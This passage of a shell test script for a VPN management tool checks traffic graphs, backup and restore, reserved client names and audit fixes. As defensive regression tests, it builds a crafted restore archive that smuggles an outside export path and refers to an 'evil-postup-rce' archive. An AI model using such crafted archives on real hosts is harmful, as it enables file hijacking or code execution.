assert datetime.datetime.fromtimestamp(d_start + 67 * 1800) == datetime.datetime(2026, 12, 15, 19, 0, 0)
assert datetime.datetime.fromtimestamp(d_start + 65 * 1800) == datetime.datetime(2026, 12, 15, 18, 0, 0)
assert datetime.datetime.fromtimestamp(d_start + 20 * 1800) == datetime.datetime(2026, 12, 14, 19, 30, 0)
d_ticks, d_rows = mod.build_daily_axes(d_start, 1800)
assert d_ticks == list(range(1, 68, 4)), f"Unexpected Daily ticks at 19:18: {d_ticks}"
assert d_rows[0][65] + d_rows[1][65] == "18", f"Expected '18' under col 65, got {d_rows[0][65]+d_rows[1][65]!r}"

# Daily at 19:30 -> col 64 = 18:00, col 0 = 10:00 renders tick & label (leading dashes = 0 <= 3)
d_end_30 = mod.floor_local_ts(datetime.datetime(2026, 12, 15, 19, 30, 0), "30m")
d_ticks_30, d_rows_30 = mod.build_daily_axes(d_end_30 - 67 * 1800, 1800)
assert d_ticks_30[0] == 0 and d_ticks_30 == list(range(0, 68, 4)), f"Expected col 0 tick at 19:30: {d_ticks_30}"
assert d_rows_30[0][0] + d_rows_30[1][0] == "10", f"Expected '10' at col 0 for 19:30 Daily: {d_rows_30[0][0]+d_rows_30[1][0]!r}"

# Weekly at 2026-12-15 19:18 (Tue) -> col 67 = 18:00, col 61 = 00:00 (day '2')
w_end = mod.floor_local_ts(ref_dt, "3h")
w_start = w_end - 67 * 10800
w_ticks, w_rows = mod.build_weekly_axes(w_start, 10800)
assert w_ticks == [5, 13, 21, 29, 37, 45, 53, 61], f"Unexpected Weekly ticks: {w_ticks}"
assert w_rows[0][61] == "2" and w_rows[0][53] == "1", f"Unexpected Weekly day labels: {[w_rows[0][c] for c in w_ticks]}"

# Weekly at 2026-12-15 09:15 (Tue) -> col 64 = Tue 00:00, col 0 = Mon 00:00 renders tick & label (leading dashes = 0 <= 7)
w_end_0 = mod.floor_local_ts(datetime.datetime(2026, 12, 15, 9, 15, 0), "3h")
w_ticks_0, w_rows_0 = mod.build_weekly_axes(w_end_0 - 67 * 10800, 10800)
assert w_ticks_0[0] == 0 and w_ticks_0 == list(range(0, 68, 8)), f"Expected col 0 tick for Weekly at 09:15: {w_ticks_0}"
assert w_rows_0[0][0] == "1", f"Expected ISO weekday '1' at col 0 for Weekly at 09:15: {w_rows_0[0][0]!r}"

# Monthly at 2026-12-15 19:18 (Tue W51) -> col 67 = Tue 12:00, col 64 = Mon 00:00 (W51)
m_end = mod.floor_local_ts(ref_dt, "12h")
m_start = m_end - 67 * 43200
m_ticks, m_rows = mod.build_monthly_axes(m_start, 43200)
assert m_ticks == [8, 22, 36, 50, 64], f"Unexpected Monthly ticks: {m_ticks}"
m_wks = [m_rows[0][c] + m_rows[1][c] for c in m_ticks]
assert m_wks == ["47", "48", "49", "50", "51"], f"Unexpected Monthly ISO weeks: {m_wks}"

# Monthly at 2026-12-19 15:00 (Sat 12:00 W51) -> col 56 = Mon 00:00, col 0 = W47 renders tick & label (leading dashes = 0 <= 13)
m_end_0 = mod.floor_local_ts(datetime.datetime(2026, 12, 19, 15, 0, 0), "12h")
m_ticks_0, m_rows_0 = mod.build_monthly_axes(m_end_0 - 67 * 43200, 43200)
assert m_ticks_0[0] == 0 and m_ticks_0 == [0, 14, 28, 42, 56], f"Expected col 0 tick for Monthly on Sat PM: {m_ticks_0}"
assert m_rows_0[0][0] + m_rows_0[1][0] == "47", f"Expected '47' at col 0 for Monthly on Sat PM: {m_rows_0[0][0]+m_rows_0[1][0]!r}"

# Yearly at 2026-12-15 -> col 67 = 2026-W51 (matches Monthly), ticks at 0,4,8,...,64 aligned to 2025-W52
curr_mon = (ref_dt - datetime.timedelta(days=ref_dt.weekday())).date()
assert curr_mon.isocalendar()[:2] == (2026, 51)
y_ticks, y_rows = mod.build_yearly_axes(curr_mon)
assert y_ticks[0] == 0 and y_ticks == list(range(0, 68, 4)), f"Unexpected Yearly ticks: {y_ticks}"
y_wks = [y_rows[0][c] + y_rows[1][c] for c in y_ticks]
assert y_wks == ["36", "40", "44", "48", "52", "04", "08", "12", "16", "20", "24", "28", "32", "36", "40", "44", "48"], f"Unexpected Yearly weeks: {y_wks}"

# Yearly across 53-week ISO year (2026-W53 -> 2027-W03): leading dashes <= 3 & strictly uniform 4-col spacing
y53_ticks, y53_rows = mod.build_yearly_axes(datetime.date(2027, 2, 1))
assert y53_ticks[0] < 4 and {y53_ticks[i] - y53_ticks[i - 1] for i in range(1, len(y53_ticks))} == {4}, f"53-week year broke uniform Yearly spacing: {y53_ticks}"
y53_wks = [y53_rows[0][c] + y53_rows[1][c] for c in y53_ticks]
assert "52" in y53_wks and "03" in y53_wks, f"Expected 52 -> 03 across 53-week 2026: {y53_wks}"

# Verify col == 0 tick & label render cleanly with 2-space gap after 6-char axis title
buf_c0 = io.StringIO()
orig_stdout_c0 = sys.stdout
sys.stdout = buf_c0
try:
    mod.render_single_graph(
        pal=mod.Palette(False), title='"Yearly" Graph (1 week / bar)',
        down_bars=[0]*68, up_bars=[0]*68, total_down=0, total_up=0,
        max_down_bps=0.0, avg_down_bps=0.0, cur_down_bps=0.0,
        max_up_bps=0.0, avg_up_bps=0.0, cur_up_bps=0.0,
        major_ticks=y_ticks, left_tail=16,
        unit_hint="Week", label_rows=y_rows,
    )
finally:
    sys.stdout = orig_stdout_c0
c0_lines = buf_c0.getvalue().splitlines()
assert c0_lines[5].startswith("    0B ├┼───┼"), f"Expected '├┼───┼' when col 0 is a tick: {c0_lines[5]!r}"
assert c0_lines[9].startswith("  Week  3   4"), f"Expected clean 2-space gap before col 0 label: {c0_lines[9]!r}"
assert c0_lines[10].startswith("        6   0"), f"Expected stacked second digit at col 0: {c0_lines[10]!r}"
PY

# Backup & restore preserve traffic.db safely
PIAWG_DIR="$STAT_DIR" "$PIAWG_BIN" -bk >/dev/null
stat_bk=$(find "$STAT_DIR/backups" -maxdepth 1 -name 'piawg-backup-*.tgz' | head -n 1)
[[ -n "$stat_bk" ]] || fail "piawg -bk did not create archive with traffic.db"
tar -tzf "$stat_bk" | grep -q 'traffic\.db$' || fail "backup archive missing traffic.db"
rm -f "$STAT_DIR/traffic.db" "$STAT_DIR/traffic.db-wal" "$STAT_DIR/traffic.db-shm"
PIAWG_DIR="$STAT_DIR" "$PIAWG_BIN" -rs "$(basename "$stat_bk")" -y >/dev/null
[[ -f "$STAT_DIR/traffic.db" ]] || fail "piawg -rs did not restore traffic.db"
python3 - "$STAT_DIR/traffic.db" "$IPHONE_PUB" << 'PY' || fail "restored traffic.db data corrupted"
import sqlite3, sys
conn = sqlite3.connect(sys.argv[1])
row = conn.execute("SELECT all_time_down_bytes, all_time_up_bytes FROM peer_state WHERE pubkey = ?", (sys.argv[2],)).fetchone()
assert row == (35000000, 3500000), f"Restored DB mismatch: {row}"
PY
pass "piawg -stat (SQLite WAL collector, tx->Down/rx->Up mapping, reboot-safe deltas, 56-col graphs, NO_COLOR, -live & backup/restore)"

# 30. Dynamic non-default server interface in -stat & blocking interface names on client creation
STAT_WG1_DIR="$TMP_ROOT/stat_wg1_test"
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$STAT_WG1_DIR" PIAWG_IFACE="wg1" PIAWG_HOST="wg1.example.com" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" >/dev/null
PIAWG_DIR="$STAT_WG1_DIR" "$PIAWG_BIN" -a phone1 -y >/dev/null
PHONE1_PUB=$(cat "$STAT_WG1_DIR/keys/phone1_pub")
WG1_COUNTER_FILE="$TMP_ROOT/wg1_counters.txt"
WG1_AWG="$TMP_ROOT/mock_awg_wg1"
cat > "$WG1_AWG" << EOF
#!/bin/bash
if [[ "\${1:-}" == "show" && "\${2:-}" == "wg1" && "\${3:-}" == "transfer" ]]; then
  cat "$WG1_COUNTER_FILE"
  exit 0
fi
exec "$MOCK_AWG" "\$@"
EOF
chmod +x "$WG1_AWG"
printf '%s\t500000\t2500000\n' "$PHONE1_PUB" > "$WG1_COUNTER_FILE"
"$ROOT_DIR/bin/piawg-stat" --poll-once --dir "$STAT_WG1_DIR" --awg "$WG1_AWG"

wg1_help=$(PIAWG_DIR="$STAT_WG1_DIR" "$PIAWG_BIN" -stat -h)
echo "$wg1_help" | grep -q "piawg -stat \[option | <client> | wg1\]" || fail "piawg -stat -h did not detect wg1 dynamically"
! echo "$wg1_help" | grep -q "awg0" || fail "piawg -stat -h hardcoded awg0 on wg1 server"

wg1_sum=$(NO_COLOR=1 PIAWG_DIR="$STAT_WG1_DIR" REAL_AWG="$WG1_AWG" "$PIAWG_BIN" -stat)
echo "$wg1_sum" | grep -q "or 'piawg -stat wg1'" || fail "wg1 summary tip missing 'piawg -stat wg1'"

wg1_agg=$(NO_COLOR=1 PIAWG_DIR="$STAT_WG1_DIR" REAL_AWG="$WG1_AWG" "$PIAWG_BIN" -stat wg1)
echo "$wg1_agg" | grep -q "::: Traffic History: wg1 (All Clients)  Updated:" || fail "wg1 aggregate header mismatch"

wg1_all_rej=$(NO_COLOR=1 PIAWG_DIR="$STAT_WG1_DIR" REAL_AWG="$WG1_AWG" "$PIAWG_BIN" -stat all 2>&1) && fail "wg1 piawg -stat all should be rejected"
echo "$wg1_all_rej" | grep -q "Usage: piawg -stat <client|wg1>" || fail "wg1 -stat all rejection missing wg1 usage: $wg1_all_rej"

wg1_awg0_rej=$(NO_COLOR=1 PIAWG_DIR="$STAT_WG1_DIR" REAL_AWG="$WG1_AWG" "$PIAWG_BIN" -stat awg0 2>&1) && fail "wg1 piawg -stat awg0 should be rejected"
echo "$wg1_awg0_rej" | grep -q "Usage: piawg -stat <client|wg1>" || fail "wg1 -stat awg0 rejection missing wg1 usage: $wg1_awg0_rej"

# A literal client named 'all' is allowed and treated as a normal client, never an aggregate alias
PIAWG_DIR="$STAT_WG1_DIR" "$PIAWG_BIN" -a all -y >/dev/null
wg1_lit_all=$(NO_COLOR=1 PIAWG_DIR="$STAT_WG1_DIR" REAL_AWG="$WG1_AWG" "$PIAWG_BIN" -stat all)
echo "$wg1_lit_all" | grep -q "::: Traffic History: all (" || fail "literal client 'all' header mismatch"
! echo "$wg1_lit_all" | grep -q "(All Clients)" || fail "literal client 'all' was treated as aggregate alias"

# Client creation must reject server interface name (exact & mixed-case) and /sys/class/net interfaces without modifying state
MOCK_SYS_NET="$TMP_ROOT/mock_sys_class_net"
mkdir -p "$MOCK_SYS_NET/eth0" "$MOCK_SYS_NET/wg0" "$MOCK_SYS_NET/pia0"
before_awg0_conf=$(cat "$STAT_DIR/awg0.conf")
for bad_name in awg0 AWG0 Awg0 lo LO; do
  rej_out=$(PIAWG_DIR="$STAT_DIR" "$PIAWG_BIN" -a "$bad_name" -y 2>&1) && fail "piawg -a should have rejected interface name '$bad_name'"
  echo "$rej_out" | grep -qi "reserved" || fail "rejection for '$bad_name' missing clear reserved error: $rej_out"
  [[ ! -f "$STAT_DIR/configs/${bad_name}.conf" && ! -f "$STAT_DIR/keys/${bad_name}_priv" ]] || fail "rejected name '$bad_name' left behind config/key files"
done
for bad_name in wg1 WG1 Wg1 eth0 ETH0 wg0 WG0 pia0 PIA0; do
  rej_out=$(PIAWG_DIR="$STAT_WG1_DIR" PIAWG_SYS_CLASS_NET="$MOCK_SYS_NET" "$PIAWG_BIN" -a "$bad_name" -y 2>&1) && fail "wg1 piawg -a should have rejected interface name '$bad_name'"
  echo "$rej_out" | grep -qi "reserved" || fail "wg1 rejection for '$bad_name' missing clear reserved error: $rej_out"
  [[ ! -f "$STAT_WG1_DIR/configs/${bad_name}.conf" && ! -f "$STAT_WG1_DIR/keys/${bad_name}_priv" ]] || fail "rejected name '$bad_name' left behind config/key files"
done
after_awg0_conf=$(cat "$STAT_DIR/awg0.conf")
[[ "$before_awg0_conf" == "$after_awg0_conf" ]] || fail "rejected client creation modified server config"
pass "dynamic interface in -stat (awg0 & wg1, no 'all' alias) & client creation blocks interface names"

# 31. Live traffic monitor 1-second default refresh interval & elapsed-time rate accuracy
LIVE_STEP_FILE="$TMP_ROOT/live_step_count"
echo "0" > "$LIVE_STEP_FILE"
LIVE_RATE_AWG="$TMP_ROOT/mock_awg_live_rate"
cat > "$LIVE_RATE_AWG" << EOF
#!/bin/bash
if [[ "\${1:-}" == "show" && "\${3:-}" == "transfer" ]]; then
  n=\$(cat "$LIVE_STEP_FILE")
  n=\$((n + 1))
  echo "\$n" > "$LIVE_STEP_FILE"
  if (( n == 1 )); then
    printf '%s\t1000000\t10000000\n' "$IPHONE_PUB"
  else
    # +1,000,000 bytes Down (server tx), +250,000 bytes Up (server rx) over ~1.0s -> ~8.0 Mbps Down, ~2.0 Mbps Up
    printf '%s\t1250000\t11000000\n' "$IPHONE_PUB"
  fi
  exit 0
fi
if [[ "\${1:-}" == "show" && "\${3:-}" == "latest-handshakes" ]]; then
  printf '%s\t%s\n' "$IPHONE_PUB" "\$(date +%s)"
  exit 0
fi
exec "$MOCK_AWG" "\$@"
EOF
chmod +x "$LIVE_RATE_AWG"

python3 - "$PIAWG_BIN" "$STAT_DIR" "$LIVE_RATE_AWG" << 'PY' || fail "Live 1-second refresh interval or rate calculation failed"
import os, re, subprocess, sys, time

piawg_bin, stat_dir, mock_awg = sys.argv[1:4]
env = os.environ.copy()
env.update({
    "NO_COLOR": "1",
    "PIAWG_DIR": stat_dir,
    "REAL_AWG": mock_awg,
    "PIAWG_STAT_LIVE_FRAMES": "2",
})
t0 = time.monotonic()
proc = subprocess.run([piawg_bin, "-stat", "-live"], env=env, capture_output=True, text=True, check=True)
elapsed = time.monotonic() - t0
out = proc.stdout

assert 0.7 <= elapsed <= 1.8, f"Expected ~1.0s between 2 live frames (default 1s interval), got {elapsed:.3f}s"
assert "(every 1 second | Ctrl+C to exit)" in out, f"Live header missing 1-second label:\n{out}"
iphone_rows = [l for l in out.splitlines() if l.startswith("iphone")]
assert len(iphone_rows) == 2, f"Expected 2 frames for iphone, got {len(iphone_rows)}"
# Second frame should show ~8.0 Mbps Down and ~2.0 Mbps Up (not halved by a hardcoded 2s divisor)
m = re.match(r"^iphone\s+([\d.]+)\s+Mbps\s+([\d.]+)\s+Mbps\b", iphone_rows[1])
assert m, f"Unexpected second-frame rate row: {iphone_rows[1]!r}"
dn_mbps, up_mbps = float(m.group(1)), float(m.group(2))
assert 6.5 <= dn_mbps <= 9.5, f"Expected ~8.0 Mbps Down over 1s, got {dn_mbps} Mbps ({iphone_rows[1]!r})"
assert 1.5 <= up_mbps <= 2.5, f"Expected ~2.0 Mbps Up over 1s, got {up_mbps} Mbps ({iphone_rows[1]!r})"
PY
pass "piawg -stat -live defaults to 1-second refresh interval with accurate elapsed-time rate math"

# 32. Batch 1 Audit Regressions (H1, H3, H4, H5, M1, M4, L1, L2, L3, L4)

# 32a. H1: IPv6 fallback strips [Peer] ULA AllowedIPs (enabled & disabled) to prevent awg-quick crash-loop / un-NATed leak, warns on dual-stack clients, and restores ULA on re-enable without touching -ipv4 peers
B1_V6_DIR="$TMP_ROOT/b1_v6_fallback"
PATH="$V6_BIN:$PATH" PIAWG_PROC_IPV6_DIR="$V6_PROC" PIAWG_ENTRYPOINT_INIT_ONLY=1 \
  PIAWG_DIR="$B1_V6_DIR" PIAWG_HOST="vpn.example.com" PIAWG_SUBNET="10.8.1" PIAWG_MTU="1280" PIAWG_IPV6_BLOCK="1" \
  REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" >/dev/null
PIAWG_DIR="$B1_V6_DIR" "$PIAWG_BIN" -a ds1 -y >/dev/null
PIAWG_DIR="$B1_V6_DIR" "$PIAWG_BIN" -a ds2 -y >/dev/null
PIAWG_DIR="$B1_V6_DIR" "$PIAWG_BIN" -off ds2 -y >/dev/null
PIAWG_DIR="$B1_V6_DIR" "$PIAWG_BIN" -a v4only -ipv4 -y >/dev/null
grep -q "^AllowedIPs = 10.8.1.2/32, fd00:10:8:1::2/128$" "$B1_V6_DIR/awg0.conf" || fail "H1 setup: ds1 missing ULA"
grep -q "^#\[disabled\] AllowedIPs = 10.8.1.3/32, fd00:10:8:1::3/128$" "$B1_V6_DIR/awg0.conf" || fail "H1 setup: disabled ds2 missing ULA"

h1_fb_out=$(
  PATH="$V6_BIN:$PATH" PIAWG_PROC_IPV6_DIR="$V6_PROC" PIAWG_ENTRYPOINT_INIT_ONLY=1 \
  PIAWG_DIR="$B1_V6_DIR" PIAWG_MTU="1200" PIAWG_IPV6_BLOCK="1" REAL_AWG="$MOCK_AWG" \
  "$ENTRYPOINT_BIN" 2>&1
)
! grep -q "fd00:" "$B1_V6_DIR/awg0.conf" || fail "H1: fallback left IPv6 ULA in awg0.conf [Peer] AllowedIPs"
grep -q "^AllowedIPs = 10.8.1.2/32$" "$B1_V6_DIR/awg0.conf" || fail "H1: ds1 IPv4 AllowedIPs corrupted on fallback"
grep -q "^#\[disabled\] AllowedIPs = 10.8.1.3/32$" "$B1_V6_DIR/awg0.conf" || fail "H1: disabled ds2 IPv4 AllowedIPs corrupted on fallback"
echo "$h1_fb_out" | grep -q "WARNING: 2 dual-stack client config(s) include IPv6" || fail "H1: missing dual-stack client warning when IPv6 leak protection is off (got: $h1_fb_out)"

# Re-enabling IPv6 leak protection (MTU=1280) restores ULA /128 for ds1 & ds2 while keeping v4only IPv4-only
PATH="$V6_BIN:$PATH" PIAWG_PROC_IPV6_DIR="$V6_PROC" PIAWG_ENTRYPOINT_INIT_ONLY=1 \
  PIAWG_DIR="$B1_V6_DIR" PIAWG_MTU="1280" PIAWG_IPV6_BLOCK="1" REAL_AWG="$MOCK_AWG" \
  "$ENTRYPOINT_BIN" >/dev/null
grep -q "^AllowedIPs = 10.8.1.2/32, fd00:10:8:1::2/128$" "$B1_V6_DIR/awg0.conf" || fail "H1: re-enabling IPv6 block did not restore ds1 ULA"
grep -q "^#\[disabled\] AllowedIPs = 10.8.1.3/32, fd00:10:8:1::3/128$" "$B1_V6_DIR/awg0.conf" || fail "H1: re-enabling IPv6 block did not restore disabled ds2 ULA"
awk '/^### begin v4only ###/{p=1;next}/^### end v4only ###/{p=0} p' "$B1_V6_DIR/awg0.conf" | grep -q "^AllowedIPs = 10.8.1.4/32$" || fail "H1: v4only unexpectedly gained IPv6 ULA"

# 32b. H3: Config-only restore & entrypoint missing-key recovery reconstruct matching server_priv/server_pub from awg0.conf
B1_H3_DIR="$TMP_ROOT/b1_h3_keys"
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$B1_H3_DIR" PIAWG_HOST="vpn.example.com" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" >/dev/null
exp_srv_priv=$(awk -F' *= *' '/^PrivateKey *=/{print $2; exit}' "$B1_H3_DIR/awg0.conf")
exp_srv_pub=$(printf '%s\n' "$exp_srv_priv" | "$MOCK_AWG" pubkey)
mkdir -p "$B1_H3_DIR/backups"
python3 -B - "$B1_H3_DIR/backups/conf-only-h3.tgz" "$B1_H3_DIR/awg0.conf" << 'PY'
import os, tarfile, sys
tgz_path, conf_path = sys.argv[1], sys.argv[2]
with tarfile.open(tgz_path, "w:gz") as tf:
    tf.add(conf_path, arcname="amneziawg/awg0.conf")
PY
PIAWG_TEST_DOCKER=1 PIAWG_DIR="$B1_H3_DIR" "$PIAWG_BIN" -rs conf-only-h3.tgz -y >/dev/null
[[ -f "$B1_H3_DIR/keys/server_priv" && -f "$B1_H3_DIR/keys/server_pub" ]] || fail "H3: conf-only restore left keys/server_priv or server_pub missing"
[[ "$(cat "$B1_H3_DIR/keys/server_pub")" == "$exp_srv_pub" ]] || fail "H3: conf-only restore derived wrong server_pub"
PIAWG_DIR="$B1_H3_DIR" "$PIAWG_BIN" -a afterconfonly -y >/dev/null
grep -q "^PublicKey = ${exp_srv_pub}$" "$B1_H3_DIR/configs/afterconfonly.conf" || fail "H3: client added after conf-only restore got mismatched server PublicKey"

rm -f "$B1_H3_DIR/keys/server_priv" "$B1_H3_DIR/keys/server_pub"
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$B1_H3_DIR" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" >/dev/null
[[ "$(cat "$B1_H3_DIR/keys/server_pub")" == "$exp_srv_pub" ]] || fail "H3: entrypoint generated mismatched server_pub instead of reconstructing from awg0.conf"

# 32c. H4: Case-insensitive reserved names (Server, setupVars) and case-insensitive duplicate client collision guard
for reserved_ci in Server SERVER setupVars setupvars SETUPVARS; do
  if PIAWG_DIR="$B1_H3_DIR" "$PIAWG_BIN" -a "$reserved_ci" -y &>/dev/null; then
    fail "H4: piawg -a accepted reserved name '$reserved_ci'"
  fi
done
if PIAWG_DIR="$B1_H3_DIR" "$PIAWG_BIN" -s setupVars &>/dev/null; then
  fail "H4: piawg -s setupVars leaked setupVars.conf"
fi
if PIAWG_DIR="$B1_H3_DIR" "$PIAWG_BIN" -r setupVars -y &>/dev/null; then
  fail "H4: piawg -r setupVars succeeded"
fi
[[ -f "$B1_H3_DIR/setupVars.conf" && "$(cat "$B1_H3_DIR/keys/server_pub")" == "$exp_srv_pub" ]] || fail "H4: setupVars.conf or server_pub altered"
if PIAWG_DIR="$B1_H3_DIR" "$PIAWG_BIN" -a AfterConfOnly -y &>/dev/null; then
  fail "H4: piawg -a accepted case-colliding duplicate client 'AfterConfOnly'"
fi

# 32d. H5: Sanitize PIAWG_EXPORT_DIR / PIAWG_EXPORT_USER on restore (Docker & native) + ancestor symlink & internal dir export block
EVIL_EXP_TARGET="$TMP_ROOT/evil_export_target"
python3 -B - "$B1_H3_DIR/backups/evil-export.tgz" "$B1_H3_DIR/awg0.conf" "$EVIL_EXP_TARGET" << 'PY'
import io, tarfile, sys
tgz_path, conf_path, exp_target = sys.argv[1:4]
with open(conf_path, "rb") as f:
    conf_bytes = f.read()
sv = f'PIAWG_HOST="vpn.example.com"\nPIAWG_DNS1="1.1.1.1"\nPIAWG_EXPORT_DIR="{exp_target}"\nPIAWG_EXPORT_USER=""\n'.encode()
with tarfile.open(tgz_path, "w:gz") as tf:
    ti1 = tarfile.TarInfo("amneziawg/awg0.conf"); ti1.size = len(conf_bytes); tf.addfile(ti1, io.BytesIO(conf_bytes))
    ti2 = tarfile.TarInfo("amneziawg/setupVars.conf"); ti2.size = len(sv); tf.addfile(ti2, io.BytesIO(sv))
PY
PIAWG_TEST_DOCKER=1 PIAWG_DIR="$B1_H3_DIR" "$PIAWG_BIN" -rs evil-export.tgz -y -force >/dev/null
grep -q '^PIAWG_EXPORT_DIR=""$' "$B1_H3_DIR/setupVars.conf" || fail "H5: Docker restore did not clear PIAWG_EXPORT_DIR when PIAWG_EXPORT_USER was empty"
PIAWG_DIR="$B1_H3_DIR" "$PIAWG_BIN" -a safeclient1 -y >/dev/null
[[ ! -e "$EVIL_EXP_TARGET" ]] || fail "H5: restored PIAWG_EXPORT_DIR wrote outside volume in Docker mode"

# Native restore without -force preserves host's pre-existing empty PIAWG_EXPORT_DIR
PIAWG_DIR="$B1_H3_DIR" "$PIAWG_BIN" -rs evil-export.tgz -y >/dev/null
grep -q '^PIAWG_EXPORT_DIR=""$' "$B1_H3_DIR/setupVars.conf" || fail "H5: native restore without -force allowed archive to hijack PIAWG_EXPORT_DIR"

# Ancestor symlink & internal $DIR export rejection
mkdir -p "$TMP_ROOT/real_parent"
ln -s "$TMP_ROOT/real_parent" "$TMP_ROOT/sym_parent"
sed -i "s|^PIAWG_EXPORT_DIR=.*|PIAWG_EXPORT_DIR=\"$TMP_ROOT/sym_parent/sub\"|" "$B1_H3_DIR/setupVars.conf"
if PIAWG_DIR="$B1_H3_DIR" "$PIAWG_BIN" -a symparentclient -y &>/dev/null; then
  fail "H5: export_client_conf followed intermediate ancestor symlink in PIAWG_EXPORT_DIR"
fi
sed -i "s|^PIAWG_EXPORT_DIR=.*|PIAWG_EXPORT_DIR=\"$B1_H3_DIR\"|" "$B1_H3_DIR/setupVars.conf"
if PIAWG_DIR="$B1_H3_DIR" "$PIAWG_BIN" -a internaldirclient -y &>/dev/null; then
  fail "H5: export_client_conf allowed PIAWG_EXPORT_DIR pointing to internal PIAWG_DIR"
fi
sed -i 's|^PIAWG_EXPORT_DIR=.*|PIAWG_EXPORT_DIR=""|' "$B1_H3_DIR/setupVars.conf"

# 32e. M1: EXIT/signal cleanup removes .restore.* staging dirs on hook failure, user cancel, and SIGINT
rm -rf "$RS_DIR"/.restore.*
if run_rs_piawg -rs evil-postup-rce.tgz -y &>/dev/null; then
  fail "M1: evil-postup-rce.tgz unexpectedly succeeded"
fi
[[ -z "$(find "$RS_DIR" -maxdepth 1 -name '.restore.*')" ]] || fail "M1: failed restore leaked .restore.* staging directory"

printf 'n\n' | TEST_NET_MODE="host" run_rs_piawg -rs 1 >/dev/null
[[ -z "$(find "$RS_DIR" -maxdepth 1 -name '.restore.*')" ]] || fail "M1: cancelled restore leaked .restore.* staging directory"

python3 -B - "$PIAWG_BIN" "$RS_DIR" "$MOCK_AWG" << 'PY' || fail "M1: SIGINT during piawg -rs leaked .restore.* staging directory"
import glob, os, pty, select, signal, subprocess, sys, time
piawg_bin, rs_dir, mock_awg = sys.argv[1:4]
env = os.environ.copy()
env.update({"PIAWG_TEST_DOCKER": "1", "PIAWG_TEST_NET_MODE": "host", "PIAWG_NO_SUDO": "1", "PIAWG_SKIP_SYNC": "1", "PIAWG_DIR": rs_dir, "REAL_AWG": mock_awg})
m_fd, s_fd = pty.openpty()
proc = subprocess.Popen([piawg_bin, "-rs", "1"], stdin=s_fd, stdout=s_fd, stderr=s_fd, env=env, close_fds=True)
os.close(s_fd)
buf = b""
deadline = time.monotonic() + 8.0
while time.monotonic() < deadline:
    r, _, _ = select.select([m_fd], [], [], 0.1)
    if r:
        chunk = os.read(m_fd, 4096)
        if not chunk:
            break
        buf += chunk
        if b"[y/N]" in buf:
            proc.send_signal(signal.SIGINT)
            break
os.close(m_fd)
proc.wait(timeout=5)
leaked = glob.glob(os.path.join(rs_dir, ".restore.*"))
assert not leaked, f"Leaked staging dirs after SIGINT: {leaked}"
PY

# 32f. M4: Base-10 leading-zero client index handling (08, 09, 010 -> #10 not #8) & noglob interactive prompt
B1_IDX_DIR="$TMP_ROOT/b1_octal_glob"
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$B1_IDX_DIR" PIAWG_HOST="vpn.example.com" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" >/dev/null
for i in $(seq 1 10); do
  PIAWG_DIR="$B1_IDX_DIR" "$PIAWG_BIN" -a "cli${i}" -y >/dev/null
done
s08_out=$(PIAWG_DIR="$B1_IDX_DIR" "$PIAWG_BIN" -s 08)
echo "$s08_out" | grep -q "Config for cli8" || fail "M4: piawg -s 08 failed or resolved wrong client"
s09_out=$(PIAWG_DIR="$B1_IDX_DIR" "$PIAWG_BIN" -s 09)
echo "$s09_out" | grep -q "Config for cli9" || fail "M4: piawg -s 09 failed or resolved wrong client"
PIAWG_DIR="$B1_IDX_DIR" "$PIAWG_BIN" -off 010 -y >/dev/null
grep -q '^#\[disabled\] ### begin cli10 ###$' "$B1_IDX_DIR/awg0.conf" || fail "M4: piawg -off 010 did not disable cli10"
grep -q '^### begin cli8 ###$' "$B1_IDX_DIR/awg0.conf" || fail "M4: piawg -off 010 wrongly disabled cli8 (octal bug)"

GLOB_CWD="$TMP_ROOT/glob_cwd"
mkdir -p "$GLOB_CWD"
touch "$GLOB_CWD/1" "$GLOB_CWD/cli1"
if (cd "$GLOB_CWD" && printf '*\n' | PIAWG_DIR="$B1_IDX_DIR" "$PIAWG_BIN" -s) &>/dev/null; then
  fail "M4: interactive prompt expanded '*' glob against CWD filenames"
fi

# 32g. L1: HeaderProtectionKey hidden in piawg -d and not passed on python3 CLI argv
! grep -q 'python3 - "\$profile" "\$hpk"' "$PIAWG_BIN" || fail "L1: HeaderProtectionKey still passed via python3 CLI argv"
run_mat_piawg -obfs 3.1 -y >/dev/null
raw_hpk=$(awk -F' *= *' '/^HeaderProtectionKey *=/{print $2; exit}' "$MAT_DIR/awg0.conf")
[[ -n "$raw_hpk" ]] || fail "L1: missing HeaderProtectionKey in MAT_DIR/awg0.conf"
l1_dbg=$(run_mat_piawg -d)
echo "$l1_dbg" | grep -q "HeaderProtectionKey = (hidden)" || fail "L1: piawg -d did not redact HeaderProtectionKey as (hidden)"
! echo "$l1_dbg" | grep -Fq "$raw_hpk" || fail "L1: piawg -d leaked raw HeaderProtectionKey secret"

# 32h. L2: PIAWG_LAN_BYPASS persisted in setupVars.conf and reported in piawg -rs container settings diff checklist
B1_LB_DIR="$TMP_ROOT/b1_lan_bypass"
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$B1_LB_DIR" PIAWG_HOST="vpn.example.com" PIAWG_LAN_BYPASS="192.168.55.0/24" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" >/dev/null
grep -q '^PIAWG_LAN_BYPASS="192.168.55.0/24"$' "$B1_LB_DIR/setupVars.conf" || fail "L2: entrypoint did not persist PIAWG_LAN_BYPASS in setupVars.conf"
PIAWG_TEST_DOCKER=1 PIAWG_TEST_NET_MODE="host" PIAWG_DIR="$B1_LB_DIR" "$PIAWG_BIN" -bk >/dev/null
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$B1_LB_DIR" PIAWG_LAN_BYPASS="" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" >/dev/null
grep -q '^PIAWG_LAN_BYPASS=""$' "$B1_LB_DIR/setupVars.conf" || fail "L2: entrypoint did not clear PIAWG_LAN_BYPASS in setupVars.conf"
